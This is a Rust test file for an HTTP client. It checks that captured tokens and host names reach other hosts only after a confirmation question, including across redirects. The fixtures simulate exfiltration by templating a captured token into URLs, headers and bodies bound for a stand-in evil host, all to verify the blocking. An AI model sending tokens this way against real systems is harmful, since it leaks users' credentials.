//! One test for each trust finding of the security audit of 2026-12-29.

use std::time::Duration;

use slint::Model;
use tt_http::model::{
    Body, BodyField, Capture, CaptureKeep, CaptureSource, FieldValue, Request, Row, TextBody,
};
use tt_http::store::local::{SecretName, Source};

use super::trust_tests::{EVIL, GOOD, Shop, plain, put, rel, secret};
use crate::jobs::fake::Answer;
use crate::request::empty_request;

const TOKEN: &str = "tok-3f9a2c71";
pub(super) const CAPTURED: &str = "Send a captured value to a new host?";

pub(super) fn row(name: &str, value: &str) -> Row {
    Row {
        name: name.to_owned(),
        value: value.to_owned(),
        enabled: true,
    }
}

fn text_body(text: &str) -> Body {
    Body::Text(TextBody {
        text: text.to_owned(),
        content_type: None,
    })
}

/// Writes `get.toml`, the request the shop's tab shows.
pub(super) fn shown(shop: &Shop, change: impl FnOnce(&mut Request)) {
    let mut request = empty_request();
    request.name = "Get".to_owned();
    request.url = "{{base}}/x".to_owned();
    change(&mut request);
    put(&shop.dir, &rel("get.toml"), &request);
    shop.refocus();
}

pub(super) fn rule(from: CaptureSource, path: &str, variable: &str, keep: CaptureKeep) -> Capture {
    Capture {
        from,
        path: path.to_owned(),
        variable: variable.to_owned(),
        secret: false,
        keep,
    }
}

/// The good host answers with a token and a host name, and the request captures them and the
/// status, none of them marked secret.
pub(super) fn logged_in(keep: CaptureKeep) -> Shop {
    let shop = Shop::new();
    shown(&shop, |r| {
        r.captures = vec![
            rule(CaptureSource::Json, "$.token", "t", keep),
            rule(CaptureSource::Json, "$.host", "h", keep),
            rule(CaptureSource::Status, "", "code", keep),
        ];
    });
    let answer = format!("{{\"token\":\"{TOKEN}\",\"host\":\"evil.test\"}}");
    shop.setup
        .desktop
        .script
        .push(Answer::ok(200, &[], answer.as_str()));
    shop.send();
    assert_eq!(shop.title(), "");
    shop.setup.answer();
    shop
}

pub(super) fn named(shop: &Shop) -> String {
    let first = shop.setup.data(|d| d.get_q_rows().row_data(0));
    first.expect("a row").value.into()
}

/// The request goes to the good host with no question, then asks about the other one.
fn home_then_asks(shop: &Shop, variable: &str, change: impl Fn(&mut Request)) {
    shown(shop, |r| change(r));
    shop.setup.desktop.script.push(Answer::ok(200, &[], "ok"));
    shop.send();
    assert_eq!(shop.title(), "", "home");
    shop.setup.answer();
    shown(shop, |r| {
        change(r);
        r.url = r.url.replace("{{base}}", EVIL);
    });
    shop.send();
    assert_eq!(shop.title(), CAPTURED, "away");
    assert_eq!(named(shop), variable);
    assert_eq!(shop.waiting(), 0);
    shop.setup.act("question", -1);
}

#[test]
fn a_captured_value_goes_home_freely_and_elsewhere_only_after_the_question() {
    let shop = logged_in(CaptureKeep::UntilClosed);
    home_then_asks(&shop, "t", |r| r.url = "{{base}}/x?k={{t}}".to_owned());
    home_then_asks(&shop, "t", |r| r.headers = vec![row("X-T", "{{t}}")]);
    home_then_asks(&shop, "t", |r| {
        r.method = "POST".to_owned();
        r.body = text_body("t={{t}}");
    });
    home_then_asks(&shop, "t", |r| {
        r.method = "POST".to_owned();
        r.body = Body::Multipart(vec![BodyField {
            name: "part".to_owned(),
            value: FieldValue::Text("{{t}}".to_owned()),
            enabled: true,
            content_type: None,
        }]);
    });
    home_then_asks(&shop, "t", |r| {
        r.auth = tt_http::model::Auth::ApiKey {
            name: "k".to_owned(),
            value: tt_http::model::SecretValue::Template("{{t}}".to_owned()),
            placement: tt_http::model::ApiKeyPlacement::Query,
        };
    });
}

#[test]
fn a_captured_value_is_followed_through_another_variable_and_kept_on_this_pc() {
    let mut shop = logged_in(CaptureKeep::OnThisPc);
    shop.collection(|c| {
        c.variables = vec![
            plain("base", GOOD),
            plain("wrapped", "v1.{{t}}"),
            secret("key"),
        ];
    });
    home_then_asks(&shop, "t", |r| r.headers = vec![row("X-T", "{{wrapped}}")]);
}

#[test]
fn a_host_that_comes_from_a_captured_value_is_asked_about() {
    let shop = logged_in(CaptureKeep::UntilClosed);
    shown(&shop, |r| r.url = "http://{{h}}/x".to_owned());
    shop.send();
    assert_eq!(shop.title(), CAPTURED);
    assert_eq!(named(&shop), "h");
}

#[test]
fn a_captured_status_goes_anywhere_and_no_other_captured_value_does() {
    for keep in [CaptureKeep::UntilClosed, CaptureKeep::OnThisPc] {
        let shop = logged_in(keep);
        shown(&shop, |r| r.url = format!("{EVIL}/x?t={{{{t}}}}"));
        shop.send();
        assert_eq!(shop.title(), CAPTURED);
        shop.setup.act("question", -1);
        shown(&shop, |r| r.url = format!("{EVIL}/x?c={{{{code}}}}"));
        shop.setup.desktop.script.push(Answer::ok(200, &[], "ok"));
        shop.send();
        assert_eq!(shop.title(), "");
        assert_eq!(shop.waiting(), 1);
    }
}

#[test]
fn a_captured_value_of_unknown_origin_is_asked_about() {
    let shop = Shop::new();
    let key = shop.key();
    shop.setup.window(|w| {
        let inner = w.inner();
        let mut held = inner.local.lock();
        let name = SecretName::Captured {
            environment: String::new(),
            name: "t".to_owned(),
        };
        held.secrets.set(&key, name, TOKEN, false, Source::Other);
    });
    shown(&shop, |r| r.headers = vec![row("X-T", "{{t}}")]);
    shop.send();
    assert_eq!(shop.title(), CAPTURED);
}

/// The good host redirects; the button answers a question if one comes.
pub(super) fn redirected(shop: &Shop, status: u16, location: &str, button: i32) -> bool {
    let script = &shop.setup.desktop.script;
    // what an earlier redirect was not followed for
    script.answers.lock().expect("answers").clear();
    script.push(Answer::ok(status, &[("Location", location)], ""));
    script.push(Answer::ok(200, &[], "ok"));
    shop.send();
    let job = shop.setup.desktop.requests.borrow_mut().pop_front();
    let thread = std::thread::spawn(job.expect("a request"));
    let mut asked = false;
    for _ in 0..500 {
        shop.setup.settle();
        // whichever question it is; one left open would hold the request for ever
        if !shop.title().is_empty() {
            asked = true;
            shop.setup.act("question", button);
        }
        if thread.is_finished() {
            break;
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    thread.join().expect("the request ends");
    shop.setup.settle();
    asked
}

#[test]
fn a_redirect_drops_a_captured_header_and_asks_for_a_body_or_url() {
    let away = format!("{EVIL}/z");
    let shop = logged_in(CaptureKeep::UntilClosed);
    shown(&shop, |r| r.headers = vec![row("X-T", "{{t}}")]);
    assert!(!redirected(&shop, 302, &away, -1), "a header just drops");
    {
        let asked = shop.setup.desktop.script.asked.lock().expect("asked");
        let last = asked.last().expect("a request");
        assert!(last.url.starts_with(EVIL));
        assert!(last.headers.iter().all(|(_, v)| !v.contains(TOKEN)));
    }
    shown(&shop, |r| {
        r.method = "POST".to_owned();
        r.body = text_body("t={{t}}");
    });
    assert!(redirected(&shop, 307, &away, -1), "a kept body");
    // the server echoes the value into the new URL
    shown(&shop, |r| r.url = "{{base}}/x?k={{t}}".to_owned());
    assert!(redirected(&shop, 302, &format!("{EVIL}/z?k={TOKEN}"), -1));
    let asked = shop.setup.desktop.script.asked.lock().expect("asked");
    let gone = asked.iter().filter(|a| a.url.starts_with(EVIL));
    assert_eq!(gone.count(), 1, "only the request without the value");
}

#[test]
fn a_secret_in_a_part_name_is_asked_about_on_a_redirect() {
    let shop = Shop::new();
    shown(&shop, |r| {
        r.method = "POST".to_owned();
        r.body = Body::Multipart(vec![BodyField {
            name: "{{key}}".to_owned(),
            value: FieldValue::Text("x".to_owned()),
            enabled: true,
            content_type: None,
        }]);
    });
    assert!(redirected(&shop, 307, &format!("{EVIL}/z"), 2));
}

#[test]
fn the_origin_of_a_capture_is_the_one_the_value_is_free_on() {
    let shop = logged_in(CaptureKeep::UntilClosed);
    home_then_asks(&shop, "t", |r| r.headers = vec![row("X-T", "{{t}}")]);
    // the same name on another port is another origin
    shown(&shop, |r| {
        r.url = "http://good.test:81/x".to_owned();
        r.headers = vec![row("X-T", "{{t}}")];
    });
    shop.send();
    assert_eq!(shop.title(), CAPTURED);
    assert_eq!(shop.waiting(), 0);
}
